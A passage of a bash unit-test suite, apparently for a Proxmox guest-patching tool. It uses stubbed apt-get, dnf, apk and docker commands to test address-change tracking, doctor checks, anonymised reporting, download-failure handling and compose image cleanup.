eq "ip watch: unseen for 90 days -> dropped" "CT102" "$(printf 'CT102\tbeta\t192.168.10.134\tdhcp\n' | ip_watch "$AS" $((A0 + 95 * 86400)) >/dev/null; cut -f1 "$AS" | paste -sd' ')"
rm -f "$AS"
AS2=$(mktemp); rm -f "$AS2"
printf 'CT105\told\t192.168.10.50\tdhcp\tBC:24:11:00:00:01\n' | ip_watch "$AS2" "$A0" >/dev/null
eq "ip watch: same ID, other MAC (new guest) -> no notice" "" "$(printf 'CT105\tepsilon\t192.168.10.61\tdhcp\tBC:24:11:00:00:02\n' | ip_watch "$AS2" $((A0 + 86400)))"
eq "ip watch: ...and it starts a fresh entry" "192.168.10.61||BC:24:11:00:00:02" "$(awk -F'\t' '$1=="CT105"{print $2"|"$4"|"$6}' "$AS2")"
eq "ip watch: same MAC, moved -> notice" "1" "$(printf 'CT105\tepsilon\t192.168.10.62\tdhcp\tBC:24:11:00:00:02\n' | ip_watch "$AS2" $((A0 + 2 * 86400)) | grep -c 'address changed 192.168.10.61 -> 192.168.10.62')"
eq "ip watch: moving back to an earlier address -> its own notice key" "ip-change:CT105:$((A0 + 3 * 86400))" "$(printf 'CT105\tepsilon\t192.168.10.61\tdhcp\tBC:24:11:00:00:02\n' | ip_watch "$AS2" $((A0 + 3 * 86400)) | cut -f1)"
eq "ip watch: old state rows without MACs still compare" "1" "$(printf 'CT109\t10.0.0.1\t%s\t\t\n' "$A0" >>"$AS2"; printf 'CT109\tx\t10.0.0.2\tdhcp\tBC:24:11:00:00:09\n' | ip_watch "$AS2" $((A0 + 86400)) | grep -c .)"
rm -f "$AS2"
eq "addr_mode DEV: the default-route NIC is static, another is dhcp -> static" static "$(printf '%s\n' 'net0: name=eth0,ip=192.168.10.4/24,gw=192.168.10.1' 'net1: name=eth1,bridge=vmbr1,ip=dhcp' | addr_mode eth0)"
eq "addr_mode DEV: the default-route NIC is dhcp -> dhcp" dhcp "$(printf '%s\n' 'net0: name=eth0,ip=192.168.10.4/24' 'net1: name=eth1,ip=dhcp' | addr_mode eth1)"
eq "addr_mode DEV: no NIC of that name (VM, tunnel) -> any NIC" dhcp "$(printf '%s\n' 'net0: virtio=BC:24:11:00:00:01,bridge=vmbr0' 'ipconfig0: ip=dhcp' | addr_mode ens18)"
eq "addr_mode DEV: name is matched whole" static "$(printf '%s\n' 'net0: name=eth1,ip=10.0.0.5/24' 'net1: name=eth10,ip=dhcp' | addr_mode eth1)"
eq "g_macs: LXC + VM style, sorted, upper-case" "BC:24:11:00:00:01,BC:24:11:00:00:0A" "$(printf '%s\n' 'net0: name=eth0,hwaddr=bc:24:11:00:00:0a,ip=dhcp' 'net1: virtio=BC:24:11:00:00:01,bridge=vmbr0' 'description: aa:bb:cc:dd:ee:ff' | g_macs)"

echo "== doctor: DHCP guests"
DG=$(mktemp -d); OLD_STATE=$PP_STATE_DIR; PP_STATE_DIR=$DG
dg_cfg='net0: name=eth0,bridge=vmbr0,ip=dhcp,type=veth'
dg() { ( g_cfg() { printf 'hostname: beta\n%s\n' "$dg_cfg"; }; g_kind() { echo lxc; }; g_name() { echo beta; }
         g_status() { echo stopped; }; g_tags() { :; }; pvesh() { echo '{"hasFeature":1}'; }
         N_OK=0; N_WARN=0; N_BAD=0; doctor_guest 102 ) 2>&1; }
eq "doctor: DHCP guest -> note, still ok" "✓|gets its address by DHCP: fine with a DHCP reservation" "$(dg | awk 'NR==1{print $1} NR==2{sub(/^ *- /,""); sub(/ on the router.*/,""); print}' | paste -sd'|')"
printf 'CT102\t192.168.10.134\t%s\t%s\t192.168.10.130\n' "$(date +%s)" "$(( $(date +%s) - 86400 ))" >"$DG/addresses.tsv"
eq "doctor: recent change -> warning" "!|address changed 192.168.10.130 -> 192.168.10.134 on $(date -d @$(( $(date +%s) - 86400 )) +%F)" "$(dg | awk 'NR==1{print $1} NR==2{sub(/^ *- /,""); sub(/: it gets.*/,""); print}' | paste -sd'|')"
dg_cfg='net0: name=eth0,bridge=vmbr0,gw=192.168.10.1,ip=192.168.10.4/24,type=veth'
eq "doctor: static guest -> no address line" "1" "$(dg | grep -c .)"
dg_cfg='net0: name=eth0,bridge=vmbr0,hwaddr=BC:24:11:00:00:0A,ip=dhcp,type=veth'
printf 'CT102\t192.168.10.134\t%s\t%s\t192.168.10.130\tBC:24:11:00:00:99\n' "$(date +%s)" "$(( $(date +%s) - 86400 ))" >"$DG/addresses.tsv"
eq "doctor: change recorded for a deleted guest with this ID -> no warning" "✓" "$(dg | awk 'NR==1{print $1}')"
printf 'CT102\t192.168.10.134\t%s\t%s\t192.168.10.130\tBC:24:11:00:00:0A\n' "$(date +%s)" "$(( $(date +%s) - 8 * 86400 ))" >"$DG/addresses.tsv"
eq "doctor: change 8 days ago -> back to a note" "✓|gets its address by DHCP (last seen 192.168.10.134)" "$(dg | awk 'NR==1{print $1} NR==2{sub(/^ *- /,""); sub(/: fine.*/,""); print}' | paste -sd'|')"
dg_cfg='net0: name=eth0,bridge=vmbr0,hwaddr=BC:24:11:00:00:0A,ip=manual,type=veth'
printf 'CT102\t192.168.10.134\t%s\t%s\t192.168.10.130\tBC:24:11:00:00:0A\n' "$(date +%s)" "$(( $(date +%s) - 86400 ))" >"$DG/addresses.tsv"
eq "doctor: unknown address mode + recent change -> warning" "!" "$(dg | awk 'NR==1{print $1}')"
eq "doctor: unknown address mode, no change -> no address line" "1" "$(rm -f "$DG/addresses.tsv"; dg | grep -c .)"

echo "== doctor: space for the root snapshot"
dsr() { # SETTING "VG LV" DATASET VG-FREE-GB "POOL-FREE POOL-SIZE" [leftover] -> doctor's line, |, its number of warnings
    local w="$2" z="$3" v="$4" p="$5" left="${6:-}"
    ( HOST_ROOT_SNAPSHOT=$1; HOST_SNAP_MIN_GB=2; HOST_SNAP_MAX_GB=16; N_OK=0; N_WARN=0; N_BAD=0
      root_lv() { [ -z "$w" ] || echo "$w"; }; root_zfs() { [ -z "$z" ] || echo "$z"; }; lvs() { [ -n "$left" ]; }
      vgs() { [ "${!#}" = "${w% *}" ] && echo "  $v"; }; zpool() { [ "${!#}" = "${z%%/*}" ] && echo "$p"; }
      doctor_snap_room; echo "|$N_WARN" ) 2>&1 | grep -v '^ *fix: ' | sed 's/^ *//' | paste -sd' '; }
G=1073741824
eq "doctor: LVM, enough free (any volume group)" "· enough space for the root snapshot before a host update: 16 GB free in volume group pbs |0" "$(dsr 1 'pbs root' '' 16.00 '')"
eq "doctor: LVM, too little free -> warning" "! no root snapshot before a host update, so no automatic rollback of the host: only 2.99 GB free in volume group pve, it takes 3 |1" "$(dsr 1 'pve root' '' 2.99 '')"
eq "doctor: LVM, 3 GB is enough (as host_snap_size_gb)" "0" "$(dsr 1 'pve root' '' 3.00 '' | sed 's/.*|//')"
eq "doctor: LVM, the last update's snapshot takes the space -> no warning" "· root snapshot of the last host update still there (pve/$HOST_SNAP_NAME) |0" "$(dsr 1 'pve root' '' 0.99 '' leftover)"
eq "doctor: ZFS, enough free" "· enough space for the root snapshot before a host update: 59 GB free in pool rpool |0" "$(dsr 1 '' rpool/ROOT/pve-1 '' "$((59 * G)) $((63 * G))")"
eq "doctor: ZFS, pool almost full -> warning" "! no root snapshot before a host update, so no automatic rollback of the host: only 5 of 100 GB free in pool rpool, it takes 2 and 10 % of the pool |1" \
    "$(dsr 1 '' rpool/ROOT/pve-1 '' "$((5 * G)) $((100 * G))")"
eq "doctor: other root file systems and HOST_ROOT_SNAPSHOT=0 -> said, no warning" "· no root snapshot before a host update, so no automatic rollback of the host: / is neither on an LVM volume nor on ZFS |0 / · no root snapshot before a host update, so no automatic rollback of the host (HOST_ROOT_SNAPSHOT=0) |0" \
    "$(dsr 1 '' '' '' '') / $(dsr 0 'pve root' '' 16.00 '')"

echo "== doctor --report (categories and counts only)"
eq "tally: most first, then by name, empty lines skipped" "debian ×2, alpine ×1, ubuntu ×1" "$(printf 'ubuntu\ndebian\n\nalpine\ndebian\n' | tally)"
eq "tally: nothing -> nothing" "" "$(tally </dev/null)"
eq "guest_os_family: lxc ostype as is, none -> unknown" "alpine|unknown" "$(printf 'ostype: alpine\n' | guest_os_family lxc)|$(printf 'cores: 1\n' | guest_os_family lxc)"
eq "guest_os_family: VMs linux/windows/other/unknown" "linux windows windows other unknown" \
   "$(for o in l26 win11 w2k8 solaris; do printf 'ostype: %s\n' "$o" | guest_os_family qemu | tr '\n' ' '; done; printf 'cores: 1\n' | guest_os_family qemu)"
RP=$(mktemp -d); mkdir -p "$RP/lxc" "$RP/qemu-server" "$RP/conf/guests.d"
printf 'hostname: secret-photos\nostype: debian\nrootfs: zfs1:subvol-102-disk-0\nnet0: ip=192.168.10.130/24\n' >"$RP/lxc/102.conf"
printf 'hostname: secret-dns\nostype: debian\n' >"$RP/lxc/103.conf"
printf 'hostname: secret-mon\nostype: alpine\n' >"$RP/lxc/105.conf"
printf 'name: secret-vm\nostype: l26\n' >"$RP/qemu-server/900.conf"
printf 'APPS=(compose:/opt/app)\nREHEARSE=1\n' >"$RP/conf/guests.d/102.conf"
printf 'tags: web;patchpilot-notify\n' >>"$RP/lxc/105.conf"
printf 'tags: patchpilot-test\n' >>"$RP/lxc/103.conf"
REP=$( unset OS_UPDATE REHEARSE MODE; hostname() { echo secret-host; }; HOSTNAME=secret-host; PP_PVE_DIR=$RP PP_CONF_DIR=$RP/conf NTFY_URL=https://ntfy.sh/secret-topic PP_BIN=/bin/false
       pvesh() { echo '[{"storage":"local","type":"dir"},{"storage":"local-lvm","type":"lvmthin"},{"storage":"zfs1","type":"zfspool"}]'; }
       pveversion() { echo 'pve-manager/9.1.2/abcdef (running kernel: 6.17.2-1-pve)'; }
       doctor_report 2>/dev/null )
eq "report: guests counted by OS family" "containers: 3 (debian ×2, alpine ×1)|vms: 1 (linux ×1)" "$(grep -E '^(containers|vms):' <<<"$REP" | paste -sd'|')"
eq "report: storage types, not names" "storage types: dir ×1, lvmthin ×1, zfspool ×1" "$(grep '^storage types:' <<<"$REP")"
eq "report: proxmox version only" "pve-manager/9.1.2/abcdef" "$(sed -n 's/^proxmox: \([^ ]*\).*/\1/p' <<<"$REP")"
eq "report: notify URL only as 'set'" "1|0" "$(grep -c 'ntfy=set' <<<"$REP")|$(grep -c 'secret-topic' <<<"$REP")"
eq "report: no names, storage IDs, addresses or the host name" "0" "$(grep -ciE "secret|zfs1|local-lvm|192\.168|/opt/app" <<<"$REP")"
eq "report: per-guest settings counted (guests.d + tags), not named" "guest configs: 1 in guests.d; rehearse=1 security-only=0 test-guests=1 notify-only=1 excluded=0" "$(grep '^guest configs:' <<<"$REP")"
rm -rf "$RP"
echo "== looking for updates that didn't work is not 'nothing to update'"
SG=$(mktemp -d)   # guests: each one's package manager is a stub in $SG/NAME; sleep only counts
gu() { local d=$SG/$1; mkdir -p "$d"; { echo '#!/bin/sh'; cat; } >"$d/$2"; printf '#!/bin/sh\necho x >>%s/slept\n' "$SG" >"$d/sleep"; chmod +x "$d/$2" "$d/sleep"; }
pend() { local g=$1; shift; ( : >"$SG/slept"; gsh() { local s=$2; shift 2; PATH="$SG/$g:$PATH" sh -c "$s" sh "$@"; }
         MAJOR_PIN_FILE=$SG/pin; os_pending 102 "$@"; wc -l <"$SG/slept" ) | paste -sd'|'; }
gu ok apt-get <<'STUB'
case "$*" in *update) exit 0 ;; *) cat "$PP_FIXTURES/apt-sim-tricky.txt" ;; esac
STUB
eq "os_pending apt: fresh lists: the numbers only, no waiting" "3 1|0" "$(pend ok apt-get)"
gu nonet apt-get <<'STUB'
case "$*" in *update) echo "W: Failed to fetch http://user:pw@deb.example.org/debian/dists/trixie/InRelease  Temporary failure resolving 'deb.example.org'" >&2
    echo "W: Some index files failed to download. They have been ignored, or old ones used instead." >&2 ;; esac
exit 0
STUB
eq "os_pending apt: exit 0 but no server reached: said, after a second try; without login and path" \
   "0 0 its package lists could not all be refreshed: Failed to fetch http://deb.example.org Temporary failure resolving 'deb.example.org'|1" "$(pend nonet apt-get)"
eq "os_pending apt norefresh: the lists are not looked at again" "0 0|0" "$(pend nonet apt-get norefresh)"
gu back apt-get <<'STUB'
case "$*" in *update) [ -s "${0%/*}/../slept" ] || echo "W: Failed to fetch http://deb.example.org/x  Connection timed out" >&2 ;; *) cat "$PP_FIXTURES/apt-sim-tricky.txt" ;; esac
exit 0
STUB
eq "os_pending apt: a short dropout: the second try is good" "3 1|1" "$(pend back apt-get)"
gu keys apt-get <<'STUB'
case "$*" in *update) echo "W: https://pkgs.example.org/InRelease: Key is stored in legacy trusted.gpg keyring" >&2 ;; esac
exit 0
STUB
eq "os_pending apt: other warnings are none of this" "0 0|0" "$(pend keys apt-get)"
gu broken apt-get <<'STUB'
case "$*" in *update) exit 0 ;; *) echo "E: Unmet dependencies. Try 'apt --fix-broken install' with no packages (or specify a solution)." >&2; exit 100 ;; esac
STUB
eq "os_pending apt: broken dependencies" \
   "0 0 apt can't work out its updates: Unmet dependencies. Try 'apt --fix-broken install' with no packages (or specify a solution).|0" "$(pend broken apt-get)"
gu dnfok dnf <<'STUB'
case "$*" in *--security) echo "openssl.x86_64  3.2  baseos" ;; *) printf 'openssl.x86_64  3.2  baseos\nvim.x86_64  9.1  appstream\n' ;; esac
exit 100
STUB
eq "os_pending dnf: updates (exit 100)" "2 1|0" "$(pend dnfok dnf)"
gu dnfgone dnf <<'STUB'
echo "Error: Failed to download metadata for repo 'gone': Cannot download repomd.xml: All mirrors were tried" >&2
exit 1
STUB
eq "os_pending dnf: one repository gone: nothing is found at all, and that is said" \
   "0 0 its package lists could not be refreshed: Failed to download metadata for repo 'gone': Cannot download repomd.xml: All mirrors were tried|1" "$(pend dnfgone dnf)"
gu apkbad apk <<'STUB'
case $1 in update) echo "WARNING: updating and opening https://dl.example.org/v3/main/x86_64/APKINDEX.tar.gz: DNS: transient error (try again later)"; exit 2 ;;
    *) printf 'Installed: Available:\nzlib-1 < 2\n' ;; esac
STUB
eq "os_pending apk: the old lists still show one update; more may be missing" \
   "1 0 its package lists could not all be refreshed: updating and opening https://dl.example.org DNS: transient error (try again later)|1" "$(pend apkbad apk)"
eq "os_pending: a guest that stops answering" "0 0 looking for them did not finish" "$( (gsh() { return 124; }; os_pending 102 apt-get) )"
eq "os_pending: no package manager (said elsewhere); no command could be run" "0 0|0 0 no command could be run in it" \
   "$( (gsh() { return 126; }; os_pending 102 none; os_pending 102 "") | paste -sd'|')"
eq "short_error: a failed connection: the first reason, without the addresses tried" \
   "Failed to fetch http://deb.example.org Cannot initiate the connection to deb.example.org:80. - connect (101: Network is unreachable)" \
   "$(short_error <<<"Failed to fetch http://deb.example.org/debian/dists/x/InRelease  Cannot initiate the connection to deb.example.org:80 (2001:db8::644). - connect (101: Network is unreachable) Could not connect to deb.example.org:80 (192.0.2.7), connection timed out")"
echo "== a failed download is not a failed update: nothing was installed, nothing to roll back (rc 75)"
# osu GUEST PM MODE [HOLD] -> "rc|pauses|why|what the package manager was told to change"
osu() { local g=$1; shift; ( : >"$SG/slept"; rm -f "$SG/did"; log() { :; }; APT_OPTS=-y
        gsh() { local s=$2; shift 2; PATH="$SG/$g:$PATH" DID=$SG/did sh -c "$s" sh "$@"; }
        o=$(os_update 102 "$@" 2>&1); echo "$?|$(wc -l <"$SG/slept")|$(download_why <<<"$o")|$(paste -sd, "$SG/did" 2>/dev/null)" ); }
gu gone404 apt-get <<'STUB'
case "$*" in *update) echo "E: The repository 'https://old.example.org x Release' does not have a Release file." >&2; exit 100 ;;
    *" -d "*) echo "Get:1 something"; echo "E: Failed to fetch http://deb.example.org/pool/x_2.deb  404  Not Found [IP: 192.0.2.7 80]" >&2; echo "E: Unable to fetch some archives, maybe run apt-get update or try with --fix-missing?" >&2; exit 100 ;;
    *-s*) cat "$PP_FIXTURES/apt-sim-tricky.txt" ;; *) echo "$*" >>"$DID" ;; esac
STUB
eq "apt: a file that can't be fetched: tried twice, nothing installed, the reason is the download's own" \
   "75|1|Failed to fetch http://deb.example.org 404 Not Found [IP: 192.0.2.7 80]|" "$(osu gone404 apt-get 1)"
eq "apt, security updates only: the same" "75|1" "$(osu gone404 apt-get security | cut -d'|' -f1,2)"
gu gone404 apt-mark <<'STUB'
[ "$1" = showhold ] || echo "$*" >>"$DID"
STUB
eq "apt with a package held back: the hold is released again" "75|1|Failed to fetch http://deb.example.org 404 Not Found [IP: 192.0.2.7 80]|hold libbad,unhold libbad" "$(osu gone404 apt-get 1 libbad)"
gu onegone apt-get <<'STUB'
case "$*" in *update) echo "E: The repository 'https://old.example.org x Release' does not have a Release file." >&2; exit 100 ;; *" -d "*) ;; *) echo "$*" >>"$DID" ;; esac
STUB
eq "apt: one source is gone: the updates of the others are installed" "0|0||-y full-upgrade,-y autoremove" "$(osu onegone apt-get 1)"
gu again apt-get <<'STUB'
case "$*" in *update) ;; *" -d "*) [ -s "${0%/*}/../slept" ] || { echo "E: Failed to fetch http://deb.example.org/x.deb  Connection timed out" >&2; exit 100; } ;; *) echo "$*" >>"$DID" ;; esac
STUB
eq "apt: a short dropout: the second try is good" "0|1|-y full-upgrade,-y autoremove" "$(osu again apt-get 1 | cut -d'|' -f1,2,4)"
gu badpost apt-get <<'STUB'
case "$*" in *update|*" -d "*) ;; *) echo "$*" >>"$DID"; echo "E: Sub-process /usr/bin/dpkg returned an error code (1)" >&2; exit 100 ;; esac
STUB
eq "apt: a package that fails to install is a failed update" "100|0|-y full-upgrade" "$(osu badpost apt-get 1 | cut -d'|' -f1,2,4)"
gu dnf404 dnf <<'STUB'
case "$*" in *--downloadonly*) printf 'Error: Error downloading packages:\n  Cannot download x-2.rpm: All mirrors were tried\n' >&2; exit 1 ;; *) echo "$*" >>"$DID" ;; esac
STUB
eq "dnf: a file that can't be fetched" "75|1|Error downloading packages: Cannot download x-2.rpm: All mirrors were tried|" "$(osu dnf404 dnf 1)"
gu apk0 apk <<'STUB'
case $1 in info) echo zlib-1 ;; upgrade) echo "ERROR: zlib-2: temporary error (try again later)"; exit 1 ;; update) exit 1 ;; esac
STUB
eq "apk: nothing could be fetched, nothing has changed" "75|0|zlib-2: temporary error (try again later)|" "$(osu apk0 apk 1)"
gu apkhalf apk <<'STUB'
case $1 in info) echo "zlib-$(cat "$DID" 2>/dev/null)" ;; upgrade) echo 2 >"$DID"; echo "ERROR: musl-2: temporary error (try again later)"; exit 1 ;; esac
STUB
eq "apk: half of it installed is a failed update" "1" "$(osu apkhalf apk 1 | cut -d'|' -f1)"
eq "bisect: a round without its packages stops the search (no innocent package gets the blame)" \
   "1|1|packages could not be downloaded: Failed to fetch http://deb.example.org Connection timed out" \
   "$( (log() { :; }; RUN_DIR=$SG; base=/dev/null; BISECT_ROUNDS=0; BISECT_ABORT=0; bisect_reset() { :; }; health_wait() { return 0; }
        os_apply_subset() { cat >/dev/null; echo "E: Failed to fetch http://deb.example.org/x.deb  Connection timed out"; return 75; }
        bisect_try 100 apt-get <<<"a 1"; echo "$?|$BISECT_ABORT|$HEALTH_MSG") )"
nl() { ( RUN_DIR=$(mktemp -d); log() { :; }; notify_due() { return 0; }; GL=CT; "$@"; not_looked_notice
         cat "$RUN_DIR/notices" 2>/dev/null; cut -f1 "$RUN_DIR/notices.kv" 2>/dev/null | head -n 1; rm -rf "$RUN_DIR" ); }
nl1() { not_looked 102 web "no DNS"; echo "$OS_NOTE"; }
nl8() { local i; for i in 1 2 3 4 5 6 7 8; do not_looked "10$i" a "no DNS"; done; }
eq "one guest: a note on its result line and one notice" "updates may be missing: no DNS|- CT102 web: updates may be missing: no DNS|not-looked:CT102" "$(nl nl1 | paste -sd'|')"
eq "eight guests: still one notice, shortened" "- 8 guests: updates may be missing|  CT101 a: no DNS|  and 2 more|not-looked:CT101,CT102,CT103,CT104,CT105,CT106,CT107,CT108" \
   "$(nl nl8 | sed '3,7d' | paste -sd'|')"
nl2() { not_looked 102 web "no DNS"; not_looked 102 web "3 package(s) could not be downloaded"; }
eq "one guest, two reasons: still one guest, the last reason" "- CT102 web: updates may be missing: 3 package(s) could not be downloaded" "$(nl nl2 | head -n 1)"
eq "nothing wrong: no notice" "" "$(nl true)"
eq "status: the note is shown under the guest's line" "1" \
   "$(d=$(mktemp -d); mkdir "$d/guests"; echo '{"results": [{"status": "ok", "os": "updates may be missing: no DNS"}]}' >"$d/guests/102.json"
      printf '102\tCT\tweb\trunning\t\t0\n' | status_render "$d" | grep -c -- '-> OS packages: updates may be missing: no DNS'; rm -rf "$d")"
# the host: the same, three tries a minute apart
eval "$(sed -n '/^apt_lists() {/,/^}/p' "$LIB/host.sh")"
al() { ( local g=$1; log() { :; }; sleep() { echo x >>"$SG/slept"; }; : >"$SG/slept"; apt-get() { "$SG/$g/apt-get" "$@"; }
         apt_lists >/dev/null; echo "$?|$LISTS_WHY|$(wc -l <"$SG/slept")" ); }
eq "host lists: fresh" "0||0" "$(al ok)"
eq "host lists: no server reached (apt-get exits 0)" "1|Failed to fetch http://deb.example.org Temporary failure resolving 'deb.example.org'|2" "$(al nonet)"
eq "host lists: a short dropout" "0||1" "$(al back)"
gu fail apt-get <<'STUB'
echo "E: The repository 'https://enterprise.example.org/debian trixie InRelease' is not signed." >&2
exit 100
STUB
eq "host lists: apt-get fails" "2|The repository 'https://enterprise.example.org trixie InRelease' is not signed.|2" "$(al fail)"
eval "$(sed -n '/^apt_fetch() {/,/^}/p' "$LIB/host.sh")"
af() { ( local g=$1; log() { :; }; sleep() { echo x >>"$SG/slept"; }; : >"$SG/slept"; APT_OPTS=(-y); apt-get() { "$SG/$g/apt-get" "$@"; }
         FETCH_WHY=""; apt_fetch >/dev/null; echo "$?|$FETCH_WHY|$(wc -l <"$SG/slept")" ); }
gu fetched apt-get <<'STUB'
[ "$*" = "-y -d full-upgrade" ] || exit 9
STUB
eq "host download: only downloads, once" "0||0" "$(af fetched)"
gu f404 apt-get <<'STUB'
case "$*" in *update) exit 0 ;; esac
echo "Get:1 http://download.example.org x"; echo "E: Failed to fetch http://download.example.org/debian/pve/x.deb  404  Not Found" >&2; echo "E: Unable to fetch some archives" >&2; exit 100
STUB
eq "host download: three tries, then the reason" "1|Failed to fetch http://download.example.org 404 Not Found|2" "$(af f404)"
eq "host run: the download comes before the root snapshot, and a failed one puts nothing on hold" "apt_fetch host_snap_create full-upgrade HOLD HOLD" \
   "$(sed -n '/^elif \[ "\$npk" -gt 0 \]; then/,/^fi/p' "$LIB/host.sh" | grep -oE 'elif ! apt_fetch|host_snap_create|\]\}" full-upgrade|>"\$HOLD"' | sed 's/.*apt_fetch/apt_fetch/; s/.*full-upgrade/full-upgrade/; s/.*HOLD.*/HOLD/' | paste -sd' ')"
rm -rf "$SG"; unset -f gu pend nl nl1 nl8 al apt_lists af apt_fetch

echo "== guests it can't update: Windows VMs, no supported package manager"
eq "is_windows: win11, w2k8, wxp, wvista yes; l26, other, none no" "0 0 0 0 1 1 1" \
   "$(for o in win11 w2k8 wxp wvista l26 other; do printf 'ostype: %s\n' "$o" | is_windows; echo -n "$? "; done; printf 'cores: 2\n' | is_windows; echo $?)"
eq "os_name: first line, quotes and backslashes stripped" "Arch Linux" "$(gsh() { printf '%s\n' 'Arch "Linux"\' 'second line'; }; os_name 102)"
RT3=$( RUN_DIR=$(mktemp -d); DRY_RUN=1; log() { :; }; OS_NOTE='not updated: no apt, dnf/yum or apk in Arch Linux'
       result "ct=102 name=beta status=ok pkgs=0"; cat "$RUN_DIR/results"; rm -rf "$RUN_DIR" )
eq "result line carries os= (so a never-patched guest doesn't read as up to date)" \
   'ct=102 name=beta status=ok pkgs=0 os="not updated: no apt, dnf/yum or apk in Arch Linux"' "$RT3"
mkdir -p "$DG/guests"
printf '{"results": [{"ct": "102", "status": "ok", "os": "not updated: no apt, dnf/yum or apk in Arch Linux"}]}' >"$DG/guests/102.json"
dg_cfg='net0: name=eth0,bridge=vmbr0,gw=192.168.10.1,ip=192.168.10.4/24,type=veth'
eq "doctor: OS not updated -> bad, with what to do" "✗|OS packages not updated: no apt, dnf/yum or apk in Arch Linux: update the OS yourself, or tag it patchpilot-exclude" \
   "$(dg | awk 'NR==1{print $1} NR==2{sub(/^ *- /,""); print}' | paste -sd'|')"
rm -f "$DG/guests/102.json"
dw() { ( g_cfg() { printf 'name: win\nostype: win11\n'; }; g_kind() { echo qemu; }; g_name() { echo win; }; g_label() { echo VM; }
         g_status() { echo running; }; g_tags() { :; }; N_OK=0; N_WARN=0; N_BAD=0; doctor_guest 300 ) 2>&1; }
eq "doctor: Windows VM -> one info line, no agent complaints" "1|VM300 win: Windows VM (skipped" "$(o=$(dw); echo "$(grep -c . <<<"$o")|$(sed -E 's/^[^V]*//; s/: Windows Update.*//' <<<"$o")")"
PP_STATE_DIR=$OLD_STATE; rm -rf "$DG"

echo "== compose_update: old images (COMPOSE_REMOVE_OLD_IMAGES), nothing else pruned"
# fake docker in the guest. app (docker.io/library/app:latest): its container moves A -> B, A is left untagged.
# side (localhost:5000/side:latest): held by the preflight, its container stays on S (untagged: the tag moved on an
# earlier night); H is an older untagged pull of side nobody uses. job:1 (on demand, no container): tagged image J.
# Z: an untagged image of another project. Untagged images carry their repository in RepoDigests.
CU=$(mktemp -d); mkdir -p "$CU/bin"
cat >"$CU/bin/docker" <<'FAKE'
#!/bin/bash
echo "$*" >>"$FD/calls"
case "$*" in
    "compose pull -q") : ;;
    "compose config --images") printf 'docker.io/library/app:latest\njob:1\nlocalhost:5000/side:latest\n' ;;
    "compose config --services") printf 'app\njob\nside\n' ;;
    "compose up -d"*) : >"$FD/up" ;;
    "compose ps -q"|"ps -aq") printf 'c-app\nc-side\n' ;;
    "images -q --no-trunc -f dangling=true") printf 'sha:Z\nsha:A\nsha:H\nsha:S\n' ;;
    "image inspect -f {{range .RepoDigests}}{{println .}}{{end}} "*) case $5 in
        sha:A) echo app@sha256:aa ;; sha:S|sha:H) echo localhost:5000/side@sha256:s ;; sha:Z) echo other@sha256:zz ;; esac ;;
    "inspect -f "*) f=$3; shift 3; for c in "$@"; do i=sha:S; [ "$c" = c-app ] && { [ -e "$FD/up" ] && i=sha:B || i=sha:A; }
        if [ "$f" = "{{.Image}}" ]; then echo "$i"; else echo "/${c#c-} $i"; fi; done ;;
    "image rm "*) echo "$3" >>"$FD/removed" ;;
esac
exit 0
FAKE
chmod +x "$CU/bin/docker"
cu() { # COMPOSE_REMOVE_OLD_IMAGES -> "output|removed ids|prune calls|up command"
    ( rm -f "$CU"/{calls,up,removed}; COMPOSE_REMOVE_OLD_IMAGES=$1; COMPOSE_PREFLIGHT=1; log() { :; }
      preflight() { PF_HELD="side"; }
      gsh() { local _id=$1 sc=$2; shift 2; ( PATH=$CU/bin:$PATH FD=$CU "${GSH_SHELL:-sh}" -c "$sc" sh "$@" ); }
      out=$(compose_update 104 "$CU")
      printf '%s|%s|%s|%s' "$out" "$(sort "$CU/removed" 2>/dev/null | paste -sd' ')" "$(grep -c prune "$CU/calls")" "$(grep '^compose up' "$CU/calls")" )
}
eq "=1: app's old image and side's older pull removed by ID; job's tagged image, side's running one, other project's kept; no prune" \
   "1 container(s) on new image, kept on current image: side, 2 old image(s) removed|sha:A sha:H|0|compose up -d --no-deps app job" "$(cu 1)"
eq "=0: the image this update replaced (A) stays, the older untagged pull (H) goes; no prune" \
   "1 container(s) on new image, kept on current image: side, 1 old image(s) removed|sha:H|0|compose up -d --no-deps app job" "$(cu 0)"
rm -rf "$CU"

echo "== docker image preflight (imgcheck.py)"
IC="python3 -I $LIB/imgcheck.py"
IWS=$(mktemp -u); D=86400
iw() { printf '%s\n' "${@:3}" | $IC wait "$IWS" "${G:-100}" /srv/app "$1" "$2" | paste -sd'|'; }
eq "image wait: a new image waits; an unchanged service doesn't" "app bbb 0 0" "$(iw 3 $((100*D)) 'app sha256:bbb sha256:aaa' 'db sha256:x sha256:x')"
eq "image wait: other guest, same project folder: its own clock" "app bbb 0 0" "$(G=101 iw 3 $((102*D)) 'app sha256:bbb sha256:aaa')"
eq "image wait: day 2 still waits; replaced on day 2 -> the wait starts again; day 5 goes in" "app bbb 2 2|app ccc 0 2|app ccc 2 4|" \
   "$(iw 3 $((102*D)) 'app sha256:bbb sha256:aaa')|$(iw 3 $((102*D)) 'app sha256:ccc sha256:aaa')|$(iw 3 $((104*D)) 'app sha256:ccc sha256:aaa')|$(iw 3 $((105*D)) 'app sha256:ccc sha256:aaa')"
eq "image wait: installed -> forgotten; the other guest's row stays" "1" "$(iw 3 $((106*D)) 'app sha256:ccc sha256:ccc' >/dev/null; wc -l <"$IWS")"
eq "image wait: a run a few minutes early still counts as N days" "app d 0 0|" "$(iw 3 $((200*D)) 'app d c')|$(iw 3 $((203*D - 1200)) 'app d c')"
iw 3 $((206*D)) 'app c c' >/dev/null
eq "image wait: a tag that changes every day goes in after 14 days" "14" "$(n=0; for i in $(seq 0 20); do [ -n "$(iw 3 $(((300+i)*D)) "app new$i c")" ] || break; n=$((n+1)); done; echo $n)"
eq "image wait: the clock set back, a damaged state file: starts again" "app e 0 0|app e 0 0" "$(iw 3 $((400*D)) 'app e c' >/dev/null; iw 3 $((390*D)) 'app e c')|$(echo garbage >"$IWS"; iw 3 $((400*D)) 'app e c')"
rm -f "$IWS"
PW=$(mktemp -d)
pf_setup() { # compose-json old-config-json new-config-json files-lines
    printf '%s' "$1" >"$PW/config.json"
    printf 'app sha256:aaaa1111aaaa\nside sha256:cccc\n' >"$PW/containers"
    printf '@@new app sha256:bbbb2222bbbb\n%s\n@@old app sha256:aaaa1111aaaa\n%s\n' "$3" "$2" >"$PW/images"
    printf '%s\n' "$4" >"$PW/files"
}
